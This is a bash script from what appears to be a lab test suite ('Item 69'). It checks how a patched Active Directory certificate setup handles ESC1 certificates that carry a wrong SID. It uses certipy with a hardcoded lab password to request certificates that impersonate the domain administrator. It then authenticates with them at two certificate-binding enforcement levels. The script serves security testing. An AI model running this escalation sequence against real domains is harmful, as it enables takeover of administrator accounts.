#!/usr/bin/env bash
# Item 69: a WRONG SID at SCBE=0 on 2762. Issue ESC1-SAN certs with (a) bob's
# SID, (b) a non-existent SID, and (c) the administrator SID as control, then
# authenticate as administrator at SCBE=0 and SCBE=2.
set -uo pipefail
BR="${BR:-patched-2762}"
. "$(dirname "$0")/lib.sh"
OUT="$EVID/69"; mkdir -p "$OUT"; cd "$LAB"
guard_branch patched-2762
r3_push_ps
: > "$OUT/run.log"
req_retry() { local out="$1"; shift; for i in 1 2 3; do req_tpl "$out" ESC1-SAN "$@"; kali "grep -q 'Successfully requested certificate' $out-req.txt" >/dev/null 2>&1 && return 0; sleep 75; done; return 1; }

log "read bob SID"
kali "certipy account -u alice@lab.local -p 'P@ssw0rd-alice' -dc-ip 10.0.0.10 -ns 10.0.0.10 -user bob read > bob-read.txt 2>&1"
BSID=$(kali_raw "grep -oE 'S-1-5-21-[0-9]+-[0-9]+-[0-9]+-[0-9]+' /tmp/r3/$BR/bob-read.txt | head -1")
[ -n "${BSID:-}" ] || BSID="$BOB_SID"
BOGUS="S-1-5-21-1111111111-2222222222-3333333333-9999"
echo "bob_sid=$BSID bogus=$BOGUS admin=$ADMIN_SID" | tee -a "$OUT/run.log"

req_retry wrongsid -upn administrator@lab.local -sid "$BSID"
req_retry badsid   -upn administrator@lab.local -sid "$BOGUS"
req_retry goodsid  -upn administrator@lab.local -sid "$ADMIN_SID"
for n in wrongsid badsid goodsid; do cert_inspect "$n"; kali "cat $n-carrier.txt" | tee -a "$OUT/run.log"; done

for scbe in 0 2; do
    set_dc "$scbe" '' "69-scbe-$scbe" | tail -4 | tee -a "$OUT/run.log"
    for n in wrongsid badsid goodsid; do
        auth_pfx "$n.pfx" "$n-admin-scbe$scbe" -username administrator -domain lab.local
    done
    kdc_events "69-scbe-$scbe" 8
done
set_dc 2 0x18 "69-restore" >/dev/null 2>&1

pull_kali_dir "/tmp/r3/$BR" "$OUT/kali"
{
  echo "item69 wrong SID at SCBE=0, branch=$BR, date=$(date '+%d/%m/%Y %H:%M:%S')"
  echo "bob_sid=$BSID bogus=$BOGUS admin=$ADMIN_SID"
  echo "--- carriers ---"; for n in wrongsid badsid goodsid; do echo "[$n]"; cat "$OUT/kali/$n-carrier.txt" 2>/dev/null; done
  for scbe in 0 2; do
    echo "--- SCBE=$scbe ---"; grep -aE 'after_scbe|after_cmm' "$OUT/state-dc-69-scbe-$scbe.txt" 2>/dev/null
    for n in wrongsid badsid goodsid; do echo "[$n]"; summary_auth "$OUT/kali/$n-admin-scbe$scbe.txt"; done
  done
} > "$OUT/summary.txt"
cat "$OUT/summary.txt"
echo "RESULT: ITEM69_DONE"
